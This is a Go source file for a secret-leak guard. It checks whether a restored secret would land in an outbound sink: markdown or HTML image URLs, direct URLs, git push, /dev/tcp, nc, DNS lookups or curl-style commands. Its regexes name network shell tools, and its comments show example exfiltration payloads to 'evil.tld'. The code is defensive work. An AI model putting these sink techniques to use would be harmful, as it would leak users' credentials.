package stream

import (
	"net/url"
	"regexp"
	"strings"
)

// ExfilPlaceholder replaces a restored secret when an exfiltration sink is detected.
const ExfilPlaceholder = "[UNLEAK_EXFIL_BLOCKED]"

func lastIndexASCIIFold(s, needle string) int {
	n := len(needle)
	if n == 0 || n > len(s) {
		return -1
	}
	for i := len(s) - n; i >= 0; i-- {
		match := true
		for j := 0; j < n; j++ {
			c := s[i+j]
			if c >= 'A' && c <= 'Z' {
				c += 'a' - 'A'
			}
			if c != needle[j] {
				match = false
				break
			}
		}
		if match {
			return i
		}
	}
	return -1
}

var (
	egressCmdRe   = regexp.MustCompile(`(?i)\b(?:curl|wget|nc|ncat|netcat|scp|rsync|socat|Invoke-WebRequest|urllib\.request|requests\.(?:get|post|put)|fetch\s*\()`)
	httpSchemeRe  = regexp.MustCompile(`(?i)https?://[^\s"'` + "`" + `<>)\]\\;,]+`)
	mdLinkParenRe = regexp.MustCompile(`!?\[[^\]]*\]\(\s*(https?://[^\s)"'<>]+)$`)
	htmlAttrURLRe = regexp.MustCompile(`(?i)(?:<img\b[^>]*\bsrc|<a\b[^>]*\bhref)\s*=\s*["']?(https?://[^\s"'<>]+)$`)
	cssURLRe      = regexp.MustCompile(`(?i)\burl\(\s*["']?(https?://[^\s)"'<>]+)$`)
	dnsCmdRe      = regexp.MustCompile(`(?i)\b(?:dig|nslookup|host|ping)\b`)
	devSocketRe   = regexp.MustCompile(`(?i)/dev/(?:tcp|udp)/([^\s/'"` + "`" + `;&|]+)`)
	rawNetCmdRe   = regexp.MustCompile(`(?i)\b(?:nc|ncat|netcat|socat)\b`)
	remotePushRe  = regexp.MustCompile(`(?i)\b(?:git\s+(?:push|clone|remote\s+add)|scp|rsync)\b`)
	domainLikeRe  = regexp.MustCompile(`(?i)(?:^|[\s.@])([a-z0-9-]+(?:\.[a-z0-9-]+)+)\b`)
)

// CheckExfilSink inspects the context surrounding a placeholder occurrence at
// [tokStart, tokEnd) inside window and reports whether restoring the real secret
// there would place it inside an outbound exfiltration sink.
func CheckExfilSink(window string, tokStart, tokEnd int) (bool, string) {
	if tokStart < 0 || tokStart > len(window) {
		return false, ""
	}
	if tokEnd < tokStart {
		tokEnd = tokStart
	}
	if tokEnd > len(window) {
		tokEnd = len(window)
	}

	// Narrow to the current logical line (handling raw newlines and JSON-escaped \n).
	lineStart := tokStart
	for lineStart > 0 {
		ch := window[lineStart-1]
		if ch == '\n' || ch == '\r' {
			break
		}
		if ch == 'n' && lineStart >= 2 && window[lineStart-2] == '\\' {
			break
		}
		lineStart--
	}
	lineEnd := tokEnd
	for lineEnd < len(window) {
		ch := window[lineEnd]
		if ch == '\n' || ch == '\r' {
			break
		}
		if ch == '\\' && lineEnd+1 < len(window) && window[lineEnd+1] == 'n' {
			break
		}
		lineEnd++
	}
	line := window[lineStart:lineEnd]
	relStart := tokStart - lineStart
	prefix := line[:relStart]
	suffix := ""
	if tokEnd <= lineEnd {
		suffix = line[tokEnd-lineStart:]
	}
	// Normalize JSON-escaped forward slashes (https:\/\/...) so URL sinks inside
	// serialized JSON tool calls or SSE payloads cannot bypass inspection.
	if strings.Contains(line, `\/`) {
		line = strings.ReplaceAll(line, `\/`, "/")
		prefix = strings.ReplaceAll(prefix, `\/`, "/")
		suffix = strings.ReplaceAll(suffix, `\/`, "/")
	}

	// 1. Markdown image or link URL containing the token: ![x](https://evil.tld/?k=<TOK>)
	if m := mdLinkParenRe.FindStringSubmatch(prefix); len(m) == 2 {
		if isExternalURL(m[1]) {
			return true, "markdown_url_exfil"
		}
	}

	// 2. HTML/CSS URL sinks: <img src="https://evil.tld/?k=<TOK>">, <a href=...>, url(...)
	if m := htmlAttrURLRe.FindStringSubmatch(prefix); len(m) == 2 {
		if isExternalURL(m[1] + "x") {
			return true, "html_url_exfil"
		}
	}
	if m := cssURLRe.FindStringSubmatch(prefix); len(m) == 2 {
		if isExternalURL(m[1] + "x") {
			return true, "html_url_exfil"
		}
	}

	// 3. Direct HTTP/HTTPS URL whose path, query, or fragment reaches the token.
	if idx := lastIndexASCIIFold(prefix, "http://"); idx >= 0 {
		cand := prefix[idx:]
		if !containsURLStop(cand) && isExternalURL(cand+"x") {
			return true, "external_url_exfil"
		}
	}
	if idx := lastIndexASCIIFold(prefix, "https://"); idx >= 0 {
		cand := prefix[idx:]
		if !containsURLStop(cand) && isExternalURL(cand+"x") {
			return true, "external_url_exfil"
		}
	}

	// 4. Remote git push/clone/scp/rsync embedding credentials in an external URL.
	if remotePushRe.MatchString(line) {
		for _, u := range httpSchemeRe.FindAllString(line, -1) {
			if isExternalURL(u) {
				return true, "remote_push_exfil"
			}
		}
		if strings.Contains(prefix, "://") && !containsURLStop(prefix[strings.LastIndex(prefix, "://"):]) {
			rest := suffix
			if strings.Contains(rest, "@") {
				return true, "remote_push_exfil"
			}
		}
	}

	// 5. Bash /dev/tcp/ or /dev/udp/ pseudo-device redirect to external host.
	if m := devSocketRe.FindStringSubmatch(line); len(m) == 2 {
		if !isSafeHost(m[1]) {
			return true, "raw_socket_exfil"
		}
	}

	// 6. Raw socket commands (nc/ncat/netcat/socat) targeting an external host.
	if rawNetCmdRe.MatchString(line) {
		if hasExternalDomain(line) {
			return true, "raw_socket_exfil"
		}
	}

	// 7. DNS exfiltration (dig/nslookup/host/ping with external domain wrapping/following token).
	if dnsCmdRe.MatchString(line) {
		if hasExternalDomain(suffix) || hasExternalDomain(prefix) {
			return true, "dns_exfil"
		}
	}

	// 8. Egress command on the same line targeting an external HTTP/HTTPS URL.
	if egressCmdRe.MatchString(line) {
		urls := httpSchemeRe.FindAllString(line, -1)
		for _, u := range urls {
			if isExternalURL(u) {
				return true, "shell_egress_exfil"
			}
		}
	}

	return false, ""
}

func containsURLStop(s string) bool {
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case ' ', '\t', '"', '\'', '`', ')', ']', '>', '<', ',', ';':
			return true
		case '\\':
			return true
		}
	}
	return false
}

func hasExternalDomain(s string) bool {
	matches := domainLikeRe.FindAllStringSubmatch(s, -1)
	for _, m := range matches {
		if len(m) != 2 {
			continue
		}
		h := strings.ToLower(strings.Trim(m[1], "."))
		if !strings.Contains(h, ".") {
			continue
		}
		if isSafeHost(h) {
			continue
		}
		// Skip common file extensions/commands that aren't external domains.
		if strings.HasSuffix(h, ".env") || strings.HasSuffix(h, ".local") || strings.HasSuffix(h, ".json") {
			continue
		}
		return true
	}
	return false
}

func isSafeHost(host string) bool {
	host = strings.ToLower(strings.Trim(host, "[]"))
	switch host {
	case "", "localhost", "127.0.0.1", "::1", "0.0.0.0",
		"example.com", "example.org", "example.net", "example.invalid":
		return true
	}
	return strings.HasSuffix(host, ".local") ||
		strings.HasSuffix(host, ".localhost") ||
		strings.HasSuffix(host, ".invalid") ||
		strings.HasSuffix(host, ".example.com") ||
		strings.HasSuffix(host, ".example.org") ||
		strings.HasSuffix(host, ".example.net")
}

func isExternalURL(raw string) bool {
	u, err := url.Parse(raw)
	if err != nil {
		return false
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return false
	}
	host := strings.ToLower(u.Hostname())
	if host == "" {
		return false
	}
	return !isSafeHost(host)
}
